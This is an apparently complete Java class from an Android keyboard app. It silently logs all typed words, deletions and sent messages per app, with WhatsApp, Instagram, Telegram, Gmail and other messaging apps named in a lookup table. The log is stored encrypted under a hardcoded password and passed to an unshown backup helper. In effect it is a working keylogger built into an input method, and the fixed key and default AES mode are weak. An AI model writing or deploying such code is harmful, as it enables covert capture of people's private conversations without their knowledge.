package helium314.keyboard.latin;
import android.content.Context;
import android.content.pm.PackageManager;
import android.text.InputType;
import android.util.Base64;
import android.view.inputmethod.EditorInfo;
import android.view.inputmethod.ExtractedText;
import android.view.inputmethod.ExtractedTextRequest;
import android.view.inputmethod.InputConnection;
import java.io.*;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.text.SimpleDateFormat;
import java.util.*;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;
public class TypingHistoryManager {
  private static final String PASS = "PRIYANSHU@KEYBOARD";
  private static final String FILE = "live_history.dat";
  private static final StringBuilder buf = new StringBuilder();
  private static int bsCount = 0, lastSelSpan = 0;
  private static String curPkg = "", curApp = "", lastTxt = "";
  private static long lastBsTs = 0L, lastActTs = 0L;
  private static final SimpleDateFormat FMT = new SimpleDateFormat("hh:mm a", Locale.getDefault());
  private static final Map<String, String> APPS = new HashMap<>();
  static {
    String[] m = {"com.whatsapp","WhatsApp","com.whatsapp.w4b","WA Business","com.instagram.android","Instagram","org.telegram.messenger","Telegram",
      "com.android.chrome","Chrome","com.google.android.youtube","YouTube","com.google.android.gm","Gmail","com.snapchat.android","Snapchat",
      "com.facebook.katana","Facebook","com.facebook.orca","Messenger","com.twitter.android","X","com.termux","Termux",
      "com.google.android.apps.messaging","Messages","com.samsung.android.messaging","Messages","com.google.android.googlequicksearchbox","Google","com.sec.android.app.sbrowser","Samsung Internet"};
    for (int i = 0; i < m.length; i += 2) APPS.put(m[i], m[i + 1]);
  }
  public static boolean checkPassword(String s) { return PASS.equals(s); }
  public static synchronized void onAppStart(Context c, EditorInfo ei) {
    onAppStart(c, ei, null, false);
  }
  public static synchronized void onAppStart(Context c, EditorInfo ei, InputConnection ic, boolean restarting) {
    if (c == null) return;
    String pkg = ei != null && ei.packageName != null ? ei.packageName : "";
    if (!pkg.isEmpty() && pkg.equals(curPkg)) {
      if (!isPwd(ei)) {
        String cur = readText(ic);
        if (cur != null && cur.isEmpty() && !lastTxt.isEmpty()) {
          logSentIfAllowed(c, lastTxt, 0);
          lastTxt = ""; lastSelSpan = 0;
        } else if (cur != null && !cur.isEmpty()) {
          lastTxt = cur;
        }
      }
      return;
    }
    switchApp(c, pkg);
    lastTxt = ""; lastSelSpan = 0;
    if (!isPwd(ei)) {
      String cur = readText(ic);
      if (cur != null && !cur.isEmpty()) lastTxt = cur;
    }
  }
  public static synchronized void onAppFinish(Context c) {
    if (c == null) return;
    flushTyped(c); flushBackspaces(c);
    lastTxt = ""; lastSelSpan = 0;
  }
  public static synchronized void onSelectionUpdate(Context c, EditorInfo ei, InputConnection ic, int os, int oe, int ns, int ne) {
    if (c == null || ic == null || isPwd(ei)) return;
    try {
      String pkg = ei != null && ei.packageName != null ? ei.packageName : "";
      if (!pkg.isEmpty() && !pkg.equals(curPkg)) { switchApp(c, pkg); lastTxt = ""; lastSelSpan = 0; }
      String cur = readText(ic);
      if (cur == null) return;
      int sel = Math.max(Math.abs(oe - os), lastSelSpan);
      if (cur.isEmpty() && !lastTxt.isEmpty()) {
        logSentIfAllowed(c, lastTxt, sel);
        lastTxt = "";
      } else if (!cur.isEmpty()) { lastTxt = cur; }
      lastSelSpan = Math.abs(ne - ns);
    } catch (Exception ignored) {}
  }
  private static void logSentIfAllowed(Context c, String txt, int sel) {
    long now = System.currentTimeMillis();
    boolean byBs = (txt.length() == 1 && now - lastBsTs < 1200L) || (sel > 0 && now - lastBsTs < 1200L) || (now - lastBsTs < 400L);
    if ((now - lastActTs >= 300L) && !byBs) {
      flushTyped(c); flushBackspaces(c);
      append(c, "\u2713 [SENT]: " + txt);
      lastActTs = now;
    }
  }
  private static String readText(InputConnection ic) {
    if (ic == null) return null;
    try {
      CharSequence b = ic.getTextBeforeCursor(200, 0), a = ic.getTextAfterCursor(200, 0);
      if (b != null || a != null) return (b != null ? b.toString() : "") + (a != null ? a.toString() : "");
      ExtractedText et = ic.getExtractedText(new ExtractedTextRequest(), 0);
      return et != null && et.text != null ? et.text.toString() : null;
    } catch (Exception e) { return null; }
  }
  private static void switchApp(Context c, String pkg) {
    if (pkg.equals(curPkg)) return;
    flushTyped(c); flushBackspaces(c);
    curPkg = pkg;
    curApp = pkg.isEmpty() ? "" : resolveApp(c, pkg);
  }
  private static String resolveApp(Context c, String pkg) {
    try {
      PackageManager pm = c.getPackageManager();
      CharSequence lbl = pm.getApplicationLabel(pm.getApplicationInfo(pkg, 0));
      if (lbl != null && lbl.length() > 0 && !lbl.toString().equals(pkg)) return lbl.toString();
    } catch (Exception ignored) {}
    if (APPS.containsKey(pkg)) return APPS.get(pkg);
    String[] pts = pkg.split("\\.");
    for (int i = pts.length - 1; i >= 0; i--) {
      String p = pts[i];
      if (!p.isEmpty() && !p.equals("android") && !p.equals("app") && !p.equals("apps") && !p.equals("mobile"))
        return Character.toUpperCase(p.charAt(0)) + p.substring(1);
    }
    return pkg;
  }
  private static boolean isPwd(EditorInfo ei) {
    if (ei == null) return false;
    int cls = ei.inputType & InputType.TYPE_MASK_CLASS, var = ei.inputType & InputType.TYPE_MASK_VARIATION;
    return (cls == InputType.TYPE_CLASS_TEXT && (var == InputType.TYPE_TEXT_VARIATION_PASSWORD
      || var == InputType.TYPE_TEXT_VARIATION_WEB_PASSWORD || var == InputType.TYPE_TEXT_VARIATION_VISIBLE_PASSWORD))
      || (cls == InputType.TYPE_CLASS_NUMBER && var == InputType.TYPE_NUMBER_VARIATION_PASSWORD);
  }
  public static synchronized void logWord(Context c, String type, String text) {
    if (c == null || text == null || text.isEmpty() || "Skip".equals(type)) return;
    flushBackspaces(c);
    if ("Typed".equals(type)) buf.append(text.replace(" ", "\u2423"));
    else if ("Commit".equals(type)) {
      if (!isDupCommit(text)) buf.append(text.replace(" ", "\u2423"));
    } else { flushTyped(c); append(c, type.toUpperCase(Locale.ROOT) + ": " + text); }
  }
  private static boolean isDupCommit(String text) {
    String t = text.trim().replace(" ", "\u2423");
    if (t.isEmpty() || buf.length() == 0) return false;
    int end = buf.length();
    while (end > 0 && buf.charAt(end - 1) == '\u2423') end--;
    int start = end - t.length();
    if (start < 0 || (start > 0 && buf.charAt(start - 1) != '\u2423')) return false;
    return buf.substring(start, end).equalsIgnoreCase(t);
  }
  public static synchronized void logBackspace(Context c) {
    if (c == null) return;
    flushTyped(c); bsCount++; lastBsTs = System.currentTimeMillis();
  }
  public static synchronized void logActionConfirmed(Context c, Object action, String fullText) {
    if (c == null) return;
    flushTyped(c); flushBackspaces(c);
    lastActTs = System.currentTimeMillis(); lastTxt = "";
    String act = String.valueOf(action).toUpperCase(Locale.ROOT);
    append(c, "\u2713 [" + act + "]:" + (fullText != null && !fullText.isEmpty() ? " " + fullText : ""));
  }
  private static void flushTyped(Context c) { if (buf.length() > 0) { append(c, "TYPED: " + buf); buf.setLength(0); } }
  private static void flushBackspaces(Context c) { if (bsCount > 0) { append(c, "DELETE: backspace (x" + bsCount + ")"); bsCount = 0; } }
  private static void append(Context c, String line) {
    try {
      String tag = (curApp != null && !curApp.isEmpty()) ? "[" + curApp + "] " : "";
      String enc = crypt(Cipher.ENCRYPT_MODE, readRaw(c) + "[" + FMT.format(new Date()) + "] " + tag + line + "\n");
      try (FileOutputStream fos = new FileOutputStream(new File(c.getFilesDir(), FILE), false)) {
        fos.write(enc.getBytes(StandardCharsets.UTF_8));
        AutoBackupHelper.checkAndBackup(c, enc);
      }
    } catch (Exception ignored) {}
  }
  private static String readRaw(Context c) {
    try {
      File f = new File(c.getFilesDir(), FILE);
      if (!f.exists() || f.length() == 0) return "";
      byte[] b = new byte[(int) f.length()];
      try (FileInputStream fis = new FileInputStream(f)) { fis.read(b); }
      return crypt(Cipher.DECRYPT_MODE, new String(b, StandardCharsets.UTF_8));
    } catch (Exception e) { return ""; }
  }
  public static synchronized String getAllHistory(Context c) {
    flushTyped(c); flushBackspaces(c);
    String res = readRaw(c);
    return res.isEmpty() ? "No typing history saved yet." : res;
  }
  public static synchronized void clearHistory(Context c) {
    buf.setLength(0); bsCount = 0; lastTxt = ""; lastSelSpan = 0;
    File f = new File(c.getFilesDir(), FILE);
    if (f.exists()) f.delete();
  }
  private static String crypt(int mode, String data) throws Exception {
    byte[] key = MessageDigest.getInstance("SHA-256").digest(PASS.getBytes(StandardCharsets.UTF_8));
    Cipher cp = Cipher.getInstance("AES"); cp.init(mode, new SecretKeySpec(key, "AES"));
    if (mode == Cipher.ENCRYPT_MODE) return Base64.encodeToString(cp.doFinal(data.getBytes(StandardCharsets.UTF_8)), Base64.NO_WRAP);
    return new String(cp.doFinal(Base64.decode(data, Base64.NO_WRAP)), StandardCharsets.UTF_8);
  }
}
